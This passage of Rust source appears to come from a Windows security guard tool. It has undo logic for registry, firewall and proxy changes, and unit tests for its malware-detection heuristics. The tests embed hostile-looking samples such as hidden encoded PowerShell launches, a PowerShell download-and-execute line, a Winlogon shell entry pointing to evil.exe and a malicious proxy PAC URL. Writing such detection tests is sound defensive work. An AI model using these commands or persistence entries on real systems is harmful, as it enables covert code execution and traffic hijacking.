            let (name, value) = (d["name"].as_str().unwrap_or_default(), d["value"].as_str().unwrap_or_default());
            key.set_value(name, &value.to_string()).map_err(|e| e.to_string())?;
            allow(&journal, entry_key(machine, path, name, value));
        }
        Some("block") => {
            let rule = d["rule"].as_str().unwrap_or_default();
            if !rule.starts_with("DelphEye block ") || !firewall(&["advfirewall", "firewall", "delete", "rule", &format!("name={rule}")]) {
                return Err("firewall".into());
            }
        }
        Some("proxy") => {
            let a = &d["after"];
            let p = Proxy { enable: a["enable"].as_u64().unwrap_or(0) as u32, server: a["server"].as_str().unwrap_or_default().into(), pac: a["pac"].as_str().unwrap_or_default().into() };
            if !set_proxy(&p) {
                return Err("write".into());
            }
            allow(&journal, proxy_key(&p));
        }
        _ => return Err("nothing".into()),
    }
    journal.add("guard", 0, 1, 0, &json!({ "action": "undo", "of": id })).map_err(|e| e.to_string())?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn entry(path: &str, name: &str, value: &str) -> Entry {
        Entry { machine: false, wow32: false, path: path.into(), name: name.into(), value: value.into(), removable: true }
    }

    #[test]
    fn new_autostart_entries_are_judged() {
        let run = r"Software\Microsoft\Windows\CurrentVersion\Run";
        assert_eq!(judge_entry(&entry(run, "Steam", r#""C:\Program Files (x86)\Steam\steam.exe" -silent"#)), None);
        assert_eq!(judge_entry(&entry(run, "x", "powershell -w hidden -enc AAAA")).map(|r| r.1), Some("ps-encoded"));
        assert_eq!(judge_entry(&entry(run, "x", r"C:\Users\me\AppData\Local\Temp\a.exe")).map(|r| r.1), Some("runs-from-temp"));
        assert_eq!(judge_entry(&entry(run, "x", r"C:\Users\me\Documents\invoice.pdf.exe")).map(|r| r.1), Some("disguised"));
        assert_eq!(judge_entry(&entry(r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run", "x", r"C:\Tools\a.exe")).map(|r| r.1), Some("policy-run"));
        let wl = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";
        assert_eq!(judge_entry(&entry(wl, "Shell", "explorer.exe")), None);
        assert_eq!(judge_entry(&entry(wl, "Shell", r"explorer.exe, C:\x\evil.exe")).map(|r| r.1), Some("winlogon"));
        assert_eq!(judge_entry(&entry(wl, "Userinit", r"C:\Windows\system32\userinit.exe,")), None);
    }

    #[test]
    fn a_foreign_proxy_is_told_from_a_local_one() {
        assert!(!foreign_proxy(&Proxy { enable: 0, server: "10.0.0.1:8080".into(), pac: String::new() }));
        assert!(!foreign_proxy(&Proxy { enable: 1, server: "127.0.0.1:8888".into(), pac: String::new() }));
        assert!(foreign_proxy(&Proxy { enable: 1, server: "45.9.1.2:3128".into(), pac: String::new() }));
        assert!(foreign_proxy(&Proxy { enable: 0, server: String::new(), pac: "http://wpad.evil/proxy.pac".into() }));
    }

    #[test]
    fn new_programs_are_judged() {
        let w = r"c:\windows";
        assert_eq!(judge_process("svchost.exe", Some(r"C:\Windows\System32\svchost.exe"), "svchost -k x", w), None);
        assert_eq!(judge_process("svchost.exe", Some(r"C:\Users\me\AppData\Roaming\svchost.exe"), "", w).map(|r| r.1), Some("masquerade"));
        assert_eq!(judge_process("scvhost.exe", None, "", w).map(|r| r.1), Some("lookalike"));
        assert_eq!(judge_process("invoice.pdf.exe", None, "", w).map(|r| r.1), Some("double-extension"));
        assert_eq!(judge_process("powershell.exe", None, "powershell -nop -w hidden -enc SQBFAFgA", w).map(|r| r.1), Some("ps-encoded"));
        assert_eq!(judge_process("code.exe", None, "code.exe .", w), None);
    }

    #[test]
    fn delpheye_never_blames_itself() {
        let mut sys = System::new().unwrap();
        sys.refresh_processes(ProcessesToUpdate::All, true);
        assert!(ours(std::process::id(), &sys));
        assert!(!ours(4, &sys), "the System process is not ours");
    }

    #[test]
    fn only_clear_attacks_are_paused() {
        // A shell launcher evaluating its own variable: reported, never paused.
        assert!(!pausable("ps-iex", "powershell.exe -NoProfile -Command $s = $env:X; Invoke-Expression -Command $s"));
        assert!(!pausable("ps-encoded", "powershell -EncodedCommand AAAA"));
        assert!(pausable("ps-encoded", "powershell -NoProfile -WindowStyle Hidden -EncodedCommand AAAA"));
        assert!(pausable("ps-download", "powershell iex (New-Object Net.WebClient).DownloadString('http://x')"));
        assert!(pausable("masquerade", ""));
        assert!(!pausable("shell-download", "cmd /c curl https://x -o a"));
    }
}
